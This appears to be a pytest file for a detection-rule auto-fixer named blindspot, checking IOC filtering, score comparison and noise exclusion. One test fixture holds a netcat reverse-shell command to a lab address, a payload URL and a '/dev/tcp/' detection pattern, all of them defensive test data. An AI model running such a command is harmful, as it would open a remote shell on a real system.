"""Regression tests for the AutoFix weaknesses the local range exposed (v1.5)."""
from types import SimpleNamespace

from blindspot import fixer


def test_learned_hints_never_learn_iocs():
    det = {"selection": {"CommandLine|contains": ["/dev/tcp/"]}, "condition": "selection"}
    ev = {"CommandLine": "nc 10.66.0.66 4444 -e /bin/sh http://10.66.0.66:8080/x aWQ7IHVuYW1lIC1hYWFhYWFh"}
    hints = [h for _, h in fixer.learned_hints(det, ev, {})]
    assert not any(fixer.is_ioc(h) for h in hints)
    assert "10.66.0.66" not in hints and "/bin/sh" in hints


def _run(overall, lab):
    return SimpleNamespace(det=1, lab=lab, eva=0, fp=0, bleed=0, overall=overall, res={"out_of_scope": []},
                           key=lambda: (1, lab, 0, 0, 0, overall))


def test_autofix_refuses_a_lab_gain_that_lowers_the_judge_score():
    old, new = _run(49.0, 2), _run(39.2, 5)   # the range case: more lab hits, worse rule
    assert not fixer._better(new, old)
    assert fixer._better(_run(55.0, 5), old)


def test_noise_filter_never_excludes_a_selected_process():
    """External AMIDES finding: AutoFix excluded net.exe from a rule that selects net.exe."""
    from blindspot import fixer

    det = {"selection": {"Image|endswith": ["\\net.exe"], "CommandLine|contains": "user"}, "condition": "selection"}

    class R:
        res = {"ben": [({"Image": "C:\\Windows\\System32\\net.exe", "CommandLine": "net user"}, "x", "y")] * 3,
               "ben_hit": [True] * 3, "mal": [], "cross": []}
    assert fixer.t_noise_filter(det, R()) is None
